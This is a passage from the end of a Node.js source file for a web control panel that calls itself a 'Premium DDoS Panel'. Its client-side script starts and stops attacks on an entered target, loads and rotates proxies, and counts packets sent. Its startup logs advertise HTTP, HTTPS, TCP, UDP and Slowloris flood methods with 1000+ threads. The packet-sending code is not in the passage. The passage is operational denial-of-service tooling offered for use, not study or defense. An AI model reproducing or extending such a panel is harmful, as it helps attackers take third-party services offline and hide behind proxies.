        if (data.success) {
            addLog(`✅ Attack started! ID: ${data.attackId}`, 'success');
        } else {
            addLog(`❌ Error: ${data.error}`, 'error');
        }
    } catch (e) {
        addLog(`❌ Connection error: ${e.message}`, 'error');
    }
};

async function stopAttack(id) {
    try {
        await fetch(`/api/stop/${id}`, { method: 'POST' });
        addLog(`⏹ Attack stopped: ID ${id}`, 'warning');
    } catch (e) {}
}

document.getElementById('stopAllBtn').onclick = async () => {
    await fetch('/api/stop-all', { method: 'POST' });
    addLog('⏹ All attacks stopped', 'warning');
};

document.getElementById('addProxyBtn').onclick = async () => {
    const input = document.getElementById('proxyInput');
    const proxy = input.value.trim();
    if (!proxy) return;
    try {
        await fetch('/api/proxy', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ proxy })
        });
        input.value = '';
        addLog(`✅ Proxy added: ${proxy}`, 'success');
        const res = await fetch('/api/proxies');
        const data = await res.json();
        dataProxies = data.proxies || [];
        renderProxies(dataProxies);
        document.getElementById('proxyCount').textContent = dataProxies.length;
    } catch (e) {}
};

async function deleteProxy(index) {
    await fetch(`/api/proxy/${index}`, { method: 'DELETE' });
    addLog(`🗑️ Proxy deleted: ${index}`, '');
    const res = await fetch('/api/proxies');
    const data = await res.json();
    dataProxies = data.proxies || [];
    renderProxies(dataProxies);
    document.getElementById('proxyCount').textContent = dataProxies.length;
}

document.getElementById('loadProxyBtn').onclick = async () => {
    const exampleProxies = [
        'socks5://127.0.0.1:1080',
        'http://127.0.0.1:8080',
        'https://127.0.0.1:8443',
        'socks5://192.168.1.100:1080',
        'http://192.168.1.101:8080'
    ];
    await fetch('/api/proxy-upload', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ proxies: exampleProxies })
    });
    addLog('📂 Example proxies loaded', 'success');
    const res = await fetch('/api/proxies');
    const data = await res.json();
    dataProxies = data.proxies || [];
    renderProxies(dataProxies);
    document.getElementById('proxyCount').textContent = dataProxies.length;
};

function refreshAttacks() {
    if (ws) {
        ws.send(JSON.stringify({ type: 'getStatus' }));
    }
}

// Enter key shortcuts
document.getElementById('proxyInput').addEventListener('keydown', (e) => {
    if (e.key === 'Enter') document.getElementById('addProxyBtn').click();
});
document.getElementById('targetInput').addEventListener('keydown', (e) => {
    if (e.key === 'Enter') document.getElementById('startBtn').click();
});

// Auto refresh stats
setInterval(async () => {
    try {
        const res = await fetch('/api/stats');
        const data = await res.json();
        document.getElementById('statAttacks').textContent = data.stats?.totalAttacks || 0;
        document.getElementById('statActive').textContent = data.activeAttacks || 0;
        document.getElementById('statPackets').textContent = (data.stats?.totalPackets || 0).toLocaleString();
    } catch (e) {}
}, 3000);

// Init
connectWS();

// Load proxies on start
(async () => {
    try {
        const res = await fetch('/api/proxies');
        const data = await res.json();
        dataProxies = data.proxies || [];
        renderProxies(dataProxies);
        document.getElementById('proxyCount').textContent = dataProxies.length;
    } catch (e) {}
})();
</script>
</body>
</html>`);
});

// ================ BAŞLAT ================
console.log('🔥 Premium DDoS Panel Başlatıldı!');
console.log('📡 Tüm metodlar aktif: HTTP, HTTPS, TCP, UDP, SLOWLORIS');
console.log('⚡ 1000+ Thread desteği | Proxy desteği');
console.log('🌐 Render uyumlu: PORT=' + PORT);